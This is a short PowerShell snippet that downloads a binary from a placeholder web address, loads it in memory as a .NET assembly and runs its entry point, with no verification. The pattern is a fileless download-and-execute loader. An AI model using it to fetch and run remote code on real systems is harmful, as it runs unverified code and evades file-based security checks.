$client = New-Object Net.WebClient
$bytes = $client.DownloadData("https://example.org/plugin.bin")
$module = [System.Reflection.Assembly]::Load($bytes)
$module.EntryPoint.Invoke($null, @())
